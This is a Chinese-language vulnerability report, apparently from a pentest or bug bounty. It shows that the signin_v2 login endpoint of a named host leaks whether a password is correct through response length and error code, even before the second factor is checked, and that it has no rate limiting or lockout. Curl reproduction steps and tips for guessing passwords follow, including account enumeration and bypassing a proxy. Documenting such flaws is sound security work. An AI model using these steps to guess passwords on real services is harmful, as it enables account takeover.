# truoux/turstatic signin_v2：口令正确性与 GA 校验态可区分（无频控/无锁定）

## 核心结论
同一个账号连发同一口令，服务端按「口令对不对」返回**两种不同长度**的响应：

| 场景 | HTTP | 长度 | 响应 |
|---|---|---|---|
| 口令**正确**，但 GA（Google Authenticator）缺失/错误 | 200 | **70B** | `{"errcode":109,...}` |
| 口令**错误** | 200 | **143B** | `{"errcode":1,...}` |
| 未注册账号 | 200 | 143B（与口令错误同形，需另做账号枚举） | `errcode 1` |

⇒ `errcode 109` 是"口令已命中、只差 GA"的**正确性 oracle**。
配合无失败计数/无锁定/无验证码升级，可把在线口令字典从"逐条看是否登录成功"
降级为"逐条看是否 70B"。

## 前置
- 一个已知存在的账号（自建即可；真实目标账号名可从注册/找回接口的枚举态取得）
- `csrftoken` 零凭据即可获得，可无限复用（未见一次性/绑定）
- 直连：`--noproxy '*'`（平台 mitm 代理对该域 TLS 握手异常 = 假阴性）

## 复现
```bash
H=api.turstatic.com; IP=13.228.139.150
C=(--noproxy '*' -sk --http1.1 --resolve $H:443:$IP -H "Host: $H" -H 'Content-Type: application/json')

# 0) 取 csrftoken（零凭据，可复用）
curl "${C[@]}" https://$H/api/v1/auth/csrftoken
# ① 错误口令基线
curl "${C[@]}" -d '{"account":"<已知存在账号>","password":"WrongPass#1","csrfToken":"<t>"}' \
  https://$H/api/v1/auth/signin_v2 -w '\n%{size_download}B\n'      # → 143B errcode 1
# ② 正确口令 + 无 GA → 命中
curl "${C[@]}" -d '{"account":"<同一账号>","password":"<正确口令>","csrfToken":"<t>"}' \
  https://$H/api/v1/auth/signin_v2 -w '\n%{size_download}B\n'      # → 70B errcode 109
```

## 判据
- 同一账号、同一路径，只改 password：143B(errcode 1) vs 70B(errcode 109) 逐字节稳定的二分；
- 连发 N 次（本例 20+ 发）无 429、无账号锁定、无验证码升级、无 csrftoken 失效。

## 常见失败原因
- 两档都 143B ⇒ 该账号不存在，先做账号枚举（未注册与错口令同形）
- 两档都 70B ⇒ 该部署关掉了 GA，此时 70B 本身就是登录成功态，按"弱口令命中"处理
- 代理接入导致长度/内容被改写 ⇒ `--noproxy '*'` 直连源站
- 请求体字段名不同（`account`/`username`/`email`）⇒ 先发 `{}` 看字段报错文案确认契约

## 边界
本条只证"口令正确性可通过响应长度区分且无频控"，不等于"已登录"——
GA 仍是第二因子；不要把 109 写成"登录成功"。